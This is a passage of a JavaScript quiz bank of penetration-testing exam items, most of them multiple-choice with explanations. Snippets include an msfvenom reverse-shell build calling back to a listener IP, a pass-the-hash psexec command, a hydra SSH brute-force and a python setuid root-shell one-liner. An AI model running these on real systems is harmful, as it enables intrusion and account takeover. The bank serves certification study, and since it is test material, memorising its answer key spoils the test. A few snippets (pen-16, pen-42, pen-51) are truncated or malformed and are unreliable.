      prompt: "During a penetration test, you discover active ransomware artifacts and an unauthorized C2 beacon already running on a client's domain controller. What should you do IMMEDIATELY?",
      options: [
        "Pause testing in that area and notify the client's emergency point of contact immediately",
        "Delete the malware to protect the client before continuing",
        "Wait until the final executive report next month to mention it",
        "Exploit the C2 server to trace the other attacker"
      ],
      answerIndex: 0,
      explanation: "Discovering an active breach or critical safety issue requires immediate out-of-band escalation to the client's designated emergency contact."
    },
    {
      id: "pen-11",
      domain: "Reconnaissance & Enumeration",
      type: "mc",
      prompt: "Review the `dig` command below. What reconnaissance technique is the tester attempting against `corp.internal`?",
      snippet: `dig axfr @ns1.corp.internal corp.internal`,
      options: [
        "DNS Zone Transfer",
        "DNS Cache Poisoning",
        "Reverse DNS PTR Sweep",
        "Subdomain Brute-Forcing"
      ],
      answerIndex: 0,
      explanation: "`axfr` requests a full DNS zone transfer; if misconfigured, the nameserver dumps all internal host records."
    },
    {
      id: "pen-12",
      domain: "Reconnaissance & Enumeration",
      type: "mc",
      prompt: "A tester queries Certificate Transparency (CT) logs (`crt.sh`) to discover internal staging subdomains without sending a single packet to the client's servers. Which type of recon is this?",
      options: [
        "Passive Reconnaissance",
        "Active Enumeration",
        "Credentialed Vulnerability Scanning",
        "Banner Grabbing"
      ],
      answerIndex: 0,
      explanation: "Querying public third-party sources like CT logs, WHOIS, or Shodan gathers intel without touching target infrastructure."
    },
    {
      id: "pen-13",
      domain: "Network & Active Directory Attacks",
      type: "mc",
      prompt: "A tester runs Responder on an internal subnet to poison LLMNR and NBT-NS broadcasts, capturing NTLMv2 challenge-response hashes. Which remediation blocks this attack at the host level?",
      options: [
        "Disable LLMNR and NetBIOS over TCP/IP via Group Policy",
        "Enable Telnet on all workstations",
        "Disable SMB signing",
        "Switch from WPA3 to WPA2"
      ],
      answerIndex: 0,
      explanation: "Disabling LLMNR and NBT-NS stops Windows hosts from broadcasting name resolution queries to untrusted local peers."
    },
    {
      id: "pen-14",
      domain: "Network & Active Directory Attacks",
      type: "mc",
      prompt: "Which Active Directory attack requests TGS tickets for service accounts with SPNs configured so their password hashes can be cracked offline?",
      options: [
        "Kerberoasting",
        "AS-REP Roasting",
        "DCSync",
        "Golden Ticket"
      ],
      answerIndex: 0,
      explanation: "Any authenticated domain user can request a TGS ticket for an SPN-linked service account and crack the RC4/AES hash offline."
    },
    {
      id: "pen-15",
      domain: "Network & Active Directory Attacks",
      type: "mc",
      prompt: "What is the primary defense against SMB Relay attacks on an internal Windows domain?",
      options: [
        "Enforce SMB Signing across all clients and servers",
        "Block ICMP echo requests",
        "Use weak local administrator passwords",
        "Enable anonymous null sessions"
      ],
      answerIndex: 0,
      explanation: "SMB Signing cryptographically verifies packet integrity, preventing a machine-in-the-middle from relaying captured NTLM auth."
    },
    {
      id: "pen-16",
      domain: "Web Application Exploitation",
      type: "mc",
      prompt: "Review the HTTP parameter below. What vulnerability is the pentester exploiting to make the web server fetch internal AWS cloud metadata?",
      snippet: `GET /fetch?url=http://169.254.169 HTTP/1.1`,
      options: [
        "Server-Side Request Forgery (SSRF)",
        "Cross-Site Request Forgery (CSRF)",
        "DOM-Based XSS",
        "HTTP Response Splitting"
      ],
      answerIndex: 0,
      explanation: "SSRF tricks the server into making requests on the attacker's behalf to internal link-local endpoints like `169.254.169.254`."
    },
    {
      id: "pen-17",
      domain: "Web Application Exploitation",
      type: "mc",
      prompt: "A web application accepts user-supplied XML input and returns the contents of `/etc/hostname` in the response. Which vulnerability is present?",
      options: [
        "XML External Entity (XXE) Injection",
        "SQL Injection",
        "Clickjacking",
        "Session Fixation"
      ],
      answerIndex: 0,
      explanation: "XXE occurs when an XML parser processes external `SYSTEM` entity references, allowing local file disclosure or SSRF."
    },
    {
      id: "pen-18",
      domain: "Web Application Exploitation",
      type: "mc",
      prompt: "What is the single most effective code-level remediation to prevent SQL Injection?",
      options: [
        "Parameterized queries (prepared statements)",
        "Client-side JavaScript input length checks",
        "Hiding database error messages only",
        "Base64-encoding user input before concatenation"
      ],
      answerIndex: 0,
      explanation: "Parameterized queries strictly separate SQL command structure from user-supplied data so input is never executed as code."
    },
    {
      id: "pen-19",
      domain: "Post-Exploitation & Privilege Escalation",
      type: "mc",
      prompt: "On a compromised Linux shell, a tester runs `sudo -l` and sees `(ALL) NOPASSWD: /usr/bin/vim`. How can the tester escalate to root?",
      options: [
        "Launch a root shell directly from inside Vim (`:!sh` or `:!/bin/bash`)",
        "Run `chmod 000 /etc/shadow`",
        "Reboot the server into single-user mode remotely",
        "Clear `/var/log/auth.log`"
      ],
      answerIndex: 0,
      explanation: "Binaries running with `sudo` that allow shell escapes (documented on GTFOBins) immediately grant root execution."
    },
    {
      id: "pen-20",
      domain: "Post-Exploitation & Privilege Escalation",
      type: "mc",
      prompt: "Which command searches a Linux filesystem for binaries with the SUID bit set, which run with the file owner's privileges?",
      snippet: `find / -perm -4000 -type f 2>/dev/null`,
      options: [
        "Finds all SUID executables owned by root or other users",
        "Lists all open listening network sockets",
        "Dumps active kernel modules",
        "Displays all cron jobs for the current user"
      ],
      answerIndex: 0,
      explanation: "Permission bit `-4000` locates SUID binaries, a primary vector for local Linux privilege escalation."
    },
    {
      id: "pen-21",
      domain: "Wireless & Mobile Attacks",
      type: "mc",
      prompt: "A tester sets up a rogue wireless access point broadcasting the exact same SSID as the target corporate Wi-Fi with a stronger signal to capture client connections. What is this attack?",
      options: [
        "Evil Twin",
        "Bluejacking",
        "Deauthentication Flood only",
        "WPS PIN Brute-Force"
      ],
      answerIndex: 0,
      explanation: "An Evil Twin impersonates a legitimate SSID to lure clients into connecting to an attacker-controlled AP."
    },
    {
      id: "pen-22",
      domain: "Attacks & Exploits",
      type: "mc",
      prompt: "What is the key difference between a bind shell and a reverse shell?",
      options: [
        "A reverse shell connects outbound from the target to the tester; a bind shell listens on the target waiting for the tester to connect",
        "A bind shell works only over UDP; a reverse shell works only over ICMP",
        "A reverse shell requires physical console access",
        "A bind shell encrypts traffic with TLS automatically"
      ],
      answerIndex: 0,
      explanation: "Reverse shells bypass inbound firewall rules by having the compromised target initiate the outbound connection to the attacker's listener."
    },
    {
      id: "pen-23",
      domain: "Tools & Command Recognition",
      type: "mc",
      prompt: "Review the command below. What is the tester using `gobuster` to enumerate?",
      snippet: `gobuster dir -u https://example.com -w /usr/share/wordlists/dirb/common.txt`,
      options: [
        "Hidden web directories and files",
        "Active Directory group policies",
        "SNMP community strings",
        "Wireless WPA2 handshakes"
      ],
      answerIndex: 0,
      explanation: "`gobuster dir` brute-forces URI paths against a web server using a wordlist to uncover unlinked endpoints."
    },
    {
      id: "pen-24",
      domain: "Tools & Command Recognition",
      type: "mc",
      prompt: "Which tool is purpose-built for automated exploitation of SQL injection vulnerabilities and database enumeration?",
      options: [
        "sqlmap",
        "nikto",
        "aircrack-ng",
        "wireshark"
      ],
      answerIndex: 0,
      explanation: "`sqlmap` automates detecting and exploiting SQL injection flaws across multiple database backends."
    },
    {
      id: "pen-25",
      domain: "Engagement Management",
      type: "mc",
      prompt: "In which penetration testing approach is the tester given zero prior knowledge of the target's internal network architecture, source code, or credentials?",
      options: [
        "Unknown Environment (Black Box)",
        "Known Environment (White Box)",
        "Partially Known Environment (Crystal Box)",
        "Tabletop Exercise"
      ],
      answerIndex: 0,
      explanation: "An unknown-environment assessment simulates an external attacker starting with no internal documentation."
    },
    {
      id: "pen-26",
      domain: "Cloud & Container Security",
      type: "mc",
      prompt: "During a cloud assessment, a tester discovers an AWS S3 bucket configured with public `ListBucket` and `GetObject` permissions containing customer backups. What flaw is this?",
      options: [
        "Overly permissive storage bucket ACL / IAM policy",
        "Container escape via privileged socket",
        "BGP route leak",
        "ARP spoofing"
      ],
      answerIndex: 0,
      explanation: "Misconfigured public S3 bucket policies are one of the most common cloud data exposure findings."
    },
    {
      id: "pen-27",
      domain: "Reporting & Cleanup",
      type: "mc",
      prompt: "After completing a penetration test and delivering the report, what must the tester do during the post-engagement cleanup phase?",
      options: [
        "Remove all uploaded web shells, test accounts, and tools, and securely purge client data per retention terms",
        "Leave backdoor accounts active for next year's retest",
        "Publish sanitized findings on social media without approval",
        "Keep raw password dumps indefinitely on a personal laptop"
      ],
      answerIndex: 0,
      explanation: "Post-engagement cleanup restores the client environment to its pre-test state so test artifacts cannot be abused later."
    },
    {
      id: "pen-28",
      domain: "Reconnaissance & Enumeration",
      type: "recall",
      prompt: "Type the default TCP port number used for modern direct SMB file sharing (heavily targeted for share enumeration and EternalBlue):",
      answers: ["445"],
      explanation: "TCP 445 is the direct SMB port targeted for null sessions, share enumeration, and SMB relay attacks."
    },
    {
      id: "pen-29",
      domain: "Reconnaissance & Enumeration",
      type: "recall",
      prompt: "Type the Nmap timing template flag that sets 'Aggressive' scan speed (commonly used in labs and fast internal assessments):",
      answers: ["-T4"],
      explanation: "`-T4` increases scan speed for reasonably fast and reliable networks without dropping as many packets as `-T5`."
    },
    {
      id: "pen-30",
      domain: "Reconnaissance & Enumeration",
      type: "recall",
      prompt: "Type the Nmap flag used to disable reverse DNS resolution on discovered IP addresses so scans run faster and generate less DNS noise:",
      answers: ["-n"],
      explanation: "`-n` tells Nmap never to perform reverse DNS lookups on active targets."
    },
    {
      id: "pen-31",
      domain: "Tools & Command Recognition",
      type: "mc",
      prompt: "Review the `enum4linux` command below. What target service is the pentester enumerating?",
      snippet: `enum4linux -a 10.10.20.15`,
      options: [
        "Windows/Samba SMB users, shares, groups, and password policies",
        "Apache Tomcat WAR deployment endpoints",
        "Wireless WPA3 PMKID hashes",
        "AWS IAM role trust policies"
      ],
      answerIndex: 0,
      explanation: "`enum4linux -a` automates SMB/RPC enumeration to pull usernames, share names, and domain password policy details."
    },
    {
      id: "pen-32",
      domain: "Web Application Exploitation",
      type: "mc",
      prompt: "Which tool acts as an intercepting HTTP/HTTPS proxy allowing pentesters to capture, modify, and replay web requests via Repeater and Intruder?",
      options: [
        "Burp Suite / OWASP ZAP",
        "Aircrack-ng",
        "John the Ripper",
        "Autopsy"
      ],
      answerIndex: 0,
      explanation: "Burp Suite and OWASP ZAP sit between the browser and web server to inspect and tamper with HTTP/HTTPS traffic."
    },
    {
      id: "pen-33",
      domain: "Post-Exploitation & Privilege Escalation",
      type: "mc",
      prompt: "Which automated enumeration script is commonly uploaded to a compromised Linux target to quickly highlight SUID binaries, writable cron jobs, kernel exploits, and exposed credentials?",
      options: [
        "LinPEAS",
        "WinPEAS",
        "Responder",
        "BloodHound"
      ],
      answerIndex: 0,
      explanation: "LinPEAS audits Linux hosts for local privilege escalation vectors (WinPEAS performs the equivalent checks on Windows)."
    },
    {
      id: "pen-34",
      domain: "Reconnaissance & Enumeration",
      type: "recall",
      prompt: "Type the Nmap flag used to perform a Ping Sweep / Host Discovery scan without running a port scan:",
      answers: ["-sn"],
      explanation: "`-sn` disables port scanning and performs host discovery only (replacing the legacy `-sP` flag)."
    },
    {
      id: "pen-35",
      domain: "Reconnaissance & Enumeration",
      type: "recall",
      prompt: "Type the Nmap flag used to save scan results simultaneously in all three major formats (Normal, XML, and Grepable):",
      answers: ["-oA"],
      explanation: "`-oA basename` outputs `.nmap`, `.xml`, and `.gnmap` files together for reporting and tool imports."
    },
    {
      id: "pen-36",
      domain: "Reconnaissance & Enumeration",
      type: "recall",
      prompt: "Type the default TCP port number used by WinRM (Windows Remote Management) over HTTP, often targeted by `evil-winrm` during post-exploitation:",
      answers: ["5985"],
      explanation: "TCP port 5985 is the default HTTP listener for WinRM (5986 is HTTPS), heavily used for remote PowerShell shells with `evil-winrm`."
    },
    {
      id: "pen-37",
      domain: "Network & Active Directory Attacks",
      type: "mc",
      prompt: "Which Active Directory graph analysis tool uses ingestors like SharpHound to map complex attack paths—such as shortest routes to Domain Admins via ACLs, local admin rights, and GPOs?",
      options: [
        "BloodHound",
        "Nikto",
        "Hydra",
        "Hashcat"
      ],
      answerIndex: 0,
      explanation: "BloodHound visualizes Active Directory relationships in a graph database to uncover non-obvious privilege escalation chains."
    },
    {
      id: "pen-38",
      domain: "Network & Active Directory Attacks",
      type: "mc",
      prompt: "Which Active Directory attack targets user accounts that have 'Do not require Kerberos preauthentication' checked, allowing a tester to request encrypted AS-REP hashes without knowing any password first?",
      options: [
        "AS-REP Roasting",
        "Kerberoasting",
        "Golden Ticket",
        "SMB Signing Bypass"
      ],
      answerIndex: 0,
      explanation: "Tools like `GetNPUsers.py` or Rubeus pull AS-REP hashes for accounts without preauthentication so they can be cracked offline."
    },
    {
      id: "pen-39",
      domain: "Network & Active Directory Attacks",
      type: "mc",
      prompt: "Review the Impacket command below. What lateral movement technique is the tester executing?",
      snippet: `impacket-psexec corp.local/administrator@10.10.20.10 -hashes aad3b435b51404eeaad3b435b51404ee:8846f7eaee8fb117ad06bdd830b7586c`,
      options: [
        "Pass-the-Hash (PtH) Remote SYSTEM Shell Execution",
        "DNS Zone Transfer",
        "ARP Cache Poisoning",
        "Offline WPA2 Handshake Cracking"
      ],
      answerIndex: 0,
      explanation: "Supplying `-hashes LM:NT` authenticates over SMB using the captured NTLM hash directly without needing the plaintext password."
    },
    {
      id: "pen-40",
      domain: "Web Application Exploitation",
      type: "mc",
      prompt: "Review the SQL injection payload below. What is the tester attempting to discover before extracting database tables?",
      snippet: `' ORDER BY 5--`,
      options: [
        "Determining the exact number of columns returned by the original SQL query for a UNION attack",
        "Deleting the entire production database",
        "Bypassing HTTPS TLS certificate pinning",
        "Cracking bcrypt password hashes"
      ],
      answerIndex: 0,
      explanation: "Incrementing `ORDER BY 1--`, `2--`, `3--` until an error occurs reveals the column count needed for `UNION SELECT`."
    },
    {
      id: "pen-41",
      domain: "Web Application Exploitation",
      type: "mc",
      prompt: "Which web vulnerability allows an attacker to trick an authenticated administrator's browser into submitting an unintended state-changing request (such as creating a new admin account) without their knowledge?",
      options: [
        "Cross-Site Request Forgery (CSRF)",
        "Stored Cross-Site Scripting (XSS)",
        "Directory Traversal",
        "Server-Side Template Injection"
      ],
      answerIndex: 0,
      explanation: "CSRF abuses automatic browser cookie transmission on cross-origin requests when anti-CSRF tokens or `SameSite` flags are missing."
    },
    {
      id: "pen-42",
      domain: "Web Application Exploitation",
      type: "mc",
      prompt: "Review the URL below tested during a web assessment. Which vulnerability is the tester probing?",
      snippet: `https://example.com`,
      options: [
        "Directory Traversal / Local File Inclusion (LFI)",
        "Cross-Site Request Forgery (CSRF)",
        "Clickjacking",
        "DNS Amplification"
      ],
      answerIndex: 0,
      explanation: "Dot-dot-slash (`../`) sequences escape the web application directory to read arbitrary local OS files like `win.ini`."
    },
    {
      id: "pen-43",
      domain: "Post-Exploitation & Privilege Escalation",
      type: "mc",
      prompt: "On a compromised Windows host, a tester runs `whoami /priv` and sees `SeImpersonatePrivilege` enabled on a service account (such as IIS `IIS APPPOOL\\DefaultAppPool`). Which attack family escalates to `NT AUTHORITY\\SYSTEM`?",
      options: [
        "Token Impersonation (PrintSpoofer / GodPotato / JuicyPotato)",
        "ARP Spoofing",
        "DNS Zone Transfer",
        "Kerberos Golden Ticket"
      ],
      answerIndex: 0,
      explanation: "Potato family exploits abuse `SeImpersonatePrivilege` to coerce a SYSTEM named-pipe authentication and impersonate its primary token."
    },
    {
      id: "pen-44",
      domain: "Post-Exploitation & Privilege Escalation",
      type: "mc",
      prompt: "Which Windows misconfiguration allows a standard user to replace an executable with their own binary when a service path contains spaces and is not enclosed in quotation marks (e.g., `C:\\Program Files\\Custom App\\service.exe`)?",
      options: [
        "Unquoted Service Path Privilege Escalation",
        "DLL Side-Loading",
        "AS-REP Roasting",
        "Pass-the-Ticket"
      ],
      answerIndex: 0,
      explanation: "Windows searches `C:\\Program.exe` and `C:\\Program Files\\Custom.exe` in order when a service path with spaces lacks quotes."
    },
    {
      id: "pen-45",
      domain: "Tools & Command Recognition",
      type: "mc",
      prompt: "Review the `hydra` command below. What attack is the tester performing?",
      snippet: `hydra -l admin -P /usr/share/wordlists/rockyou.txt ssh://10.10.20.25`,
      options: [
        "Online SSH Password Brute-Force Attack Against User 'admin'",
        "Offline NTLM Hash Cracking",
        "Wireless Deauthentication Flood",
        "Passive Subdomain Enumeration"
      ],
      answerIndex: 0,
      explanation: "`hydra` performs fast online network credential brute-forcing against protocols like SSH, RDP, FTP, and HTTP forms."
    },
    {
      id: "pen-46",
      domain: "Tools & Command Recognition",
      type: "mc",
      prompt: "Review the `hashcat` command below. What does `-m 1000` instruct Hashcat to crack?",
      snippet: `hashcat -m 1000 hashes.txt /usr/share/wordlists/rockyou.txt`,
      options: [
        "Windows NTLM Password Hashes",
        "Linux SHA-512 Crypt Hashes",
        "Kerberos 5 TGS-REP (Kerberoast) Hashes",
        "WPA2 PMKID Handshake Hashes"
      ],
      answerIndex: 0,
      explanation: "In Hashcat, mode `1000` cracks raw NTLM hashes (`1800` is sha512crypt, `13100` is Kerberoast TGS, `22000` is WPA-PBKDF2)."
    },
    {
      id: "pen-47",
      domain: "Engagement Management",
      type: "mc",
      prompt: "During an authorized penetration test, a tester accidentally triggers a crash on a legacy production database server. What is the FIRST step the tester should take?",
      options: [
        "Stop testing that target immediately and notify the client's technical point of contact per the Rules of Engagement escalation plan",
        "Hide the crash from the final report so the client doesn't notice",
        "Run an aggressive `-T5` Nmap scan against the rest of the subnet",
        "Delete the server's system logs to cover tracks"
      ],
      answerIndex: 0,
      explanation: "Any unintended service disruption or outage requires immediate transparency and communication with the client contact."
    },
    {
      id: "pen-48",
      domain: "Wireless & Mobile Attacks",
      type: "mc",
      prompt: "Which wireless attack captures the PMKID directly from a single EAPOL frame sent by a WPA2/WPA3-transition router without needing any wireless clients to be connected or deauthenticated?",
      options: [
        "PMKID Clientless Attack (hcxdumptool)",
        "WPS Push-Button Attack",
        "Bluetooth Bluesnarfing",
        "RFID Relay Attack"
      ],
      answerIndex: 0,
      explanation: "The PMKID attack extracts the RSN IE PMKID directly from the AP's first EAPOL message for offline cracking."
    },
    {
      id: "pen-49",
      domain: "Reconnaissance & Enumeration",
      type: "recall",
      prompt: "Type the Nmap flag used to perform a TCP Connect scan (required when running Nmap without raw-socket root privileges):",
      answers: ["-sT"],
      explanation: "`-sT` completes the full TCP 3-way handshake via OS system calls when raw packet privileges (`-sS`) are unavailable."
    },
    {
      id: "pen-50",
      domain: "Reconnaissance & Enumeration",
      type: "recall",
      prompt: "Type the Nmap flag used to specify decoy IP addresses (`-D RND:10`) to obscure your real scanner IP in target logs:",
      answers: ["-D"],
      explanation: "`-D` sends spoofed decoy packets alongside your real scan packets to clutter IDS and firewall logs."
    },
    {
      id: "pen-51",
      domain: "Reconnaissance & Enumeration",
      type: "mc",
      prompt: "Review the `ffuf` command below. What is the tester enumerating?",
      snippet: `ffuf -u https://example.com -H "Host: https://example.com" -w subdomains.txt -fs 4242`,
      options: [
        "Hidden Virtual Hosts (VHosts) Served on the Same Web Server IP",
        "SNMP v2c Community Strings",
        "Active Directory Kerberos SPNs",
        "Wireless WPA2 4-Way Handshakes"
      ],
      answerIndex: 0,
      explanation: "Fuzzing the HTTP `Host:` header uncovers internal virtual hosts hosted on a web server even without public DNS entries."
    },
    {
      id: "pen-52",
      domain: "Reconnaissance & Enumeration",
      type: "mc",
      prompt: "Which OSINT search engine queries pre-crawled internet banners for exposed servers, ICS devices, and databases without touching the target?",
      options: [
        "Shodan / Censys",
        "Metasploit",
        "Responder",
        "Aircrack-ng"
      ],
      answerIndex: 0,
      explanation: "Shodan and Censys let testers gather passive banner and port intelligence without sending packets to client infrastructure."
    },
    {
      id: "pen-53",
      domain: "Network & Active Directory Attacks",
      type: "mc",
      prompt: "Which Active Directory attack coerces a Domain Controller to authenticate over HTTP to an attacker listener (e.g., PetitPotam) and relays it to AD CS (`ESC8`)?",
      options: [
        "NTLM Authentication Coercion + AD CS Relay",
        "DNS Cache Poisoning",
        "ARP Table Exhaustion",
        "Bluetooth Bluebugging"
      ],
      answerIndex: 0,
      explanation: "Relaying coerced DC authentication to an HTTP AD CS web enrollment endpoint lets attackers enroll a DC certificate and take over the domain."
    },
    {
      id: "pen-54",
      domain: "Network & Active Directory Attacks",
      type: "mc",
      prompt: "Which Python tool suite provides `secretsdump.py`, `GetUserSPNs.py`, and `wmiexec.py` for Active Directory exploitation from Linux?",
      options: [
        "Impacket",
        "Nikto",
        "Gobuster",
        "Wireshark"
      ],
      answerIndex: 0,
      explanation: "Impacket implements SMB, MSRPC, Kerberos, and NTLM protocols for Active Directory enumeration and lateral movement."
    },
    {
      id: "pen-55",
      domain: "Web Application Exploitation",
      type: "mc",
      prompt: "How does a tester escalate a Local File Inclusion (LFI) vulnerability into Remote Code Execution (RCE) on a PHP web server?",
      snippet: `GET /index.php?page=/var/log/apache2/access.log&cmd=id HTTP/1.1`,
      options: [
        "Log Poisoning (injecting PHP code into User-Agent so it writes to access.log, then including the log file)",
        "ARP Spoofing the default gateway",
        "Flooding UDP port 53 with malformed queries",
        "Running a wireless deauthentication attack"
      ],
      answerIndex: 0,
      explanation: "Log poisoning writes PHP webshell code into a readable server log file via HTTP headers and triggers execution via LFI."
    },
    {
      id: "pen-56",
      domain: "Web Application Exploitation",
      type: "mc",
      prompt: "Which flaw occurs when a web app signs JSON Web Tokens (JWTs) with HS256 using a weak, dictionary-guessable secret key?",
      options: [
        "Weak JWT Signing Secret Allowing Offline Brute-Force & Token Forgery",
        "Directory Traversal",
        "Clickjacking",
        "SYN Flood"
      ],
      answerIndex: 0,
      explanation: "Cracking a weak HS256 secret offline (with Hashcat `-m 16500`) lets a tester forge arbitrary admin JWT claims."
    },
    {
      id: "pen-57",
      domain: "Post-Exploitation & Privilege Escalation",
      type: "mc",
      prompt: "On Linux, a tester finds a root-owned cron script (`/opt/scripts/backup.sh`) with world-writable permissions (`-rwxrwxrwx`). How do they escalate to root?",
      options: [
        "Append a reverse shell or SUID bash copy command to `/opt/scripts/backup.sh` and wait for cron to execute it",
        "Delete `/etc/passwd`",
        "Run `nmap -sU 127.0.0.1`",
        "Disable SSH on port 22"
      ],
      answerIndex: 0,
      explanation: "Appending commands to a world-writable script executed by a root cron job grants root execution on the next scheduled run."
    },
    {
      id: "pen-58",
      domain: "Post-Exploitation & Privilege Escalation",
      type: "mc",
      prompt: "When `AlwaysInstallElevated` is enabled in both HKLM and HKCU on Windows, how can a standard user escalate to SYSTEM?",
      options: [
        "Run `msiexec /quiet /qn /i payload.msi` with a malicious MSI installer that executes with SYSTEM privileges",
        "Change the desktop wallpaper",
        "Flush the DNS resolver cache",
        "Run `ipconfig /release`"
      ],
      answerIndex: 0,
      explanation: "`AlwaysInstallElevated` instructs Windows Installer to run any `.msi` package with full `NT AUTHORITY\\SYSTEM` privileges."
    },
    {
      id: "pen-59",
      domain: "Post-Exploitation & Pivoting",
      type: "mc",
      prompt: "After compromising a dual-homed web server, which tool creates a SOCKS5 or TUN tunnel so Kali tools can scan an isolated internal subnet?",
      options: [
        "Chisel / Ligolo-ng / SSH Dynamic Port Forwarding (`ssh -D`)",
        "Nikto",
        "Aircrack-ng",
        "ExifTool"
      ],
      answerIndex: 0,
      explanation: "Pivoting tools like Ligolo-ng, Chisel, and `ssh -D` tunnel internal network traffic through a compromised foothold host."
    },
    {
      id: "pen-60",
      domain: "Tools & Command Recognition",
      type: "mc",
      prompt: "Review the `msfvenom` command below. What does it generate?",
      snippet: `msfvenom -p linux/x64/shell_reverse_tcp LHOST=10.10.14.5 LPORT=4444 -f elf -o shell.elf`,
      options: [
        "A 64-bit Linux ELF binary that connects back to 10.10.14.5:4444 with a reverse shell",
        "A PowerShell script that disables Windows Defender",
        "An Nmap XML scan report",
        "A wireless WPA2 wordlist"
      ],
      answerIndex: 0,
      explanation: "`msfvenom` builds standalone reverse-shell binaries configured with your listener IP (`LHOST`) and port (`LPORT`)."
    },
    {
      id: "pen-61",
      domain: "Cloud & Container Security",
      type: "mc",
      prompt: "Inside a compromised Docker container, a tester sees `/var/run/docker.sock` mounted inside the container. What does this enable?",
      options: [
        "Container Escape to Host Root by launching a new privileged container mounting the host `/` filesystem",
        "Passive Wi-Fi packet sniffing only",
        "Changing AWS root billing settings",
        "Resetting physical switch VLANs"
      ],
      answerIndex: 0,
      explanation: "Access to the host Docker socket grants full control over the Docker daemon, enabling immediate host root escape."
    },
    {
      id: "pen-62",
      domain: "Engagement Management",
      type: "mc",
      prompt: "Which engagement type pairs offensive attack emulation directly with SOC defenders to verify alerts and tune detection gaps?",
      options: [
        "Purple Team Exercise",
        "Passive OSINT Audit",
        "Physical Badge Check",
        "Compliance Paper Review"
      ],
      answerIndex: 0,
      explanation: "Purple teaming combines red-team emulation with blue-team telemetry review to improve detection coverage."
    },
    {
      id: "pen-63",
      domain: "Reporting & Cleanup",
      type: "mc",
      prompt: "Why should every technical finding in a pentest report include a clear business impact statement alongside CVSS and remediation?",
      options: [
        "So executives understand real operational/financial risk and prioritize remediation resources",
        "To increase the PDF page count",
        "To avoid writing reproduction steps",
        "Because CVSS scores cannot be included in reports"
      ],
      answerIndex: 0,
      explanation: "Translating technical flaws into concrete business risk helps leadership prioritize fixes."
    },
        {
      id: "pen-64",
      domain: "Reconnaissance & Enumeration",
      type: "recall",
      prompt: "Type the Nmap flag used to perform a TCP FIN scan (sending packets with only the FIN flag set to slip past basic stateless firewalls):",
      answers: ["-sF"],
      explanation: "`-sF` sends TCP FIN packets; closed ports respond with RST while open/filtered ports drop the packet silently."
    },
    {
      id: "pen-65",
      domain: "Reconnaissance & Enumeration",
      type: "recall",
      prompt: "Type the Nmap flag used to perform a TCP Null scan (sending TCP packets with zero flags set):",
      answers: ["-sN"],
      explanation: "`-sN` sets all TCP header flags to zero (`0`), evading legacy stateless packet filters."
    },
    {
      id: "pen-66",
      domain: "Reconnaissance & Enumeration",
      type: "recall",
      prompt: "Type the Nmap flag used to perform an Xmas scan (setting the FIN, PSH, and URG flags simultaneously):",
      answers: ["-sX"],
      explanation: "`-sX` lights up the FIN, PSH, and URG flags like a Christmas tree to probe RFC-compliant TCP stacks."
    },
    {
      id: "pen-67",
      domain: "Reconnaissance & Enumeration",
      type: "mc",
      prompt: "Review the `nikto` command below. What is the pentester scanning?",
      snippet: `nikto -h https://example.com`,
      options: [
        "Web Server Misconfigurations, Outdated Headers, Default Files, and Dangerous HTTP Methods",
        "Wireless WPA2 Handshakes",
        "Active Directory Kerberos SPNs",
        "Local Linux SUID Binaries"
      ],
      answerIndex: 0,
      explanation: "`nikto` is a classic web server scanner that checks for exposed backup files, default admin pages, and missing security headers."
    },
    {
      id: "pen-68",
      domain: "Reconnaissance & Enumeration",
      type: "mc",
      prompt: "Review the `wpscan` command below. What is the `--enumerate u,vp` flag targeting?",
      snippet: `wpscan --url https://example.com --enumerate u,vp`,
      options: [
        "Enumerating WordPress Usernames and Vulnerable Plugins",
        "Dumping Active Directory NTDS.dit Hashes",
        "Scanning Cisco BGP Routing Tables",
        "Cracking NTLMv2 Challenge Responses"
      ],
      answerIndex: 0,
      explanation: "`wpscan` enumerates WordPress users (`u`) and vulnerable plugins (`vp`) to find outdated components."
    },
    {
      id: "pen-69",
      domain: "Network & Active Directory Attacks",
      type: "mc",
      prompt: "Review the `crackmapexec` / `netexec` command below. What is the tester checking across the `10.10.20.0/24` subnet?",
      snippet: `nxc smb 10.10.20.0/24 -u 'j.doe' -p 'Winter2026!' --shares`,
      options: [
        "Testing Credential Validity Across Subnet Hosts and Listing Accessible SMB Shares",
        "Running a Passive Wireless Deauthentication Attack",
        "Performing an External BGP Route Hijack",
        "Generating a Self-Signed TLS Certificate"
      ],
      answerIndex: 0,
      explanation: "NetExec (`nxc`) tests credentials across entire subnets and flags hosts where the user has read/write share access or `(Pwn3d!)` local admin rights."
    },
    {
      id: "pen-70",
      domain: "Network & Active Directory Attacks",
      type: "mc",
      prompt: "Which Active Directory attack abuses an overly permissive Certificate Template (such as `ESC1` with `ENROLLEE_SUPPLIES_SUBJECT` enabled) to request a certificate for `Administrator@corp.local` and authenticate as Domain Admin?",
      options: [
        "AD CS (Active Directory Certificate Services) Template Abuse",
        "ARP Cache Poisoning",
        "DNS Sinkholing",
        "MAC Address Flooding"
      ],
      answerIndex: 0,
      explanation: "Tools like Certipy enumerate vulnerable AD CS templates where low-privileged users can specify an arbitrary Subject Alternative Name (SAN)."
    },
    {
      id: "pen-71",
      domain: "Web Application Exploitation",
      type: "mc",
      prompt: "Review the HTTP request below. A tester changes {user: bob, role: user} to {user: bob, role: admin} in a POST body and gains admin privileges. What vulnerability is this?",
      snippet: "POST /api/v1/profile/update HTTP/1.1 | {user: bob, role: admin}",
      options: [
        "Mass Assignment (Over-Posting)",
        "Stored Cross-Site Scripting (XSS)",
        "Clickjacking",
        "DNS Zone Transfer"
      ],
      answerIndex: 0,
      explanation: "Mass assignment occurs when backend frameworks automatically bind incoming JSON fields directly to internal model attributes without an allowlist."
    },
    {
      id: "pen-72",
      domain: "Web Application Exploitation",
      type: "mc",
      prompt: "Which web vulnerability occurs when an application processes untrusted input inside an XPath expression to query XML user databases without parameterization?",
      options: [
        "XPath Injection",
        "ARP Spoofing",
        "VLAN Hopping",
        "SYN Flood"
      ],
      answerIndex: 0,
      explanation: "XPath injection manipulates XML query logic (such as `' or '1'='1`) to bypass authentication or extract full XML documents."
    },
    {
      id: "pen-73",
      domain: "Post-Exploitation & Privilege Escalation",
      type: "mc",
      prompt: "On a compromised Linux host, a tester runs `getcap -r / 2>/dev/null` and discovers `/usr/bin/python3 = cap_setuid+ep`. How does the tester escalate to root?",
      options: [
        "Execute `python3 -c 'import os; os.setuid(0); os.system(\"/bin/bash\")'` to spawn a root shell",
        "Reboot the system into BIOS setup",
        "Delete `/etc/resolv.conf`",
        "Run `ping -c 1 127.0.0.1`"
      ],
      answerIndex: 0,
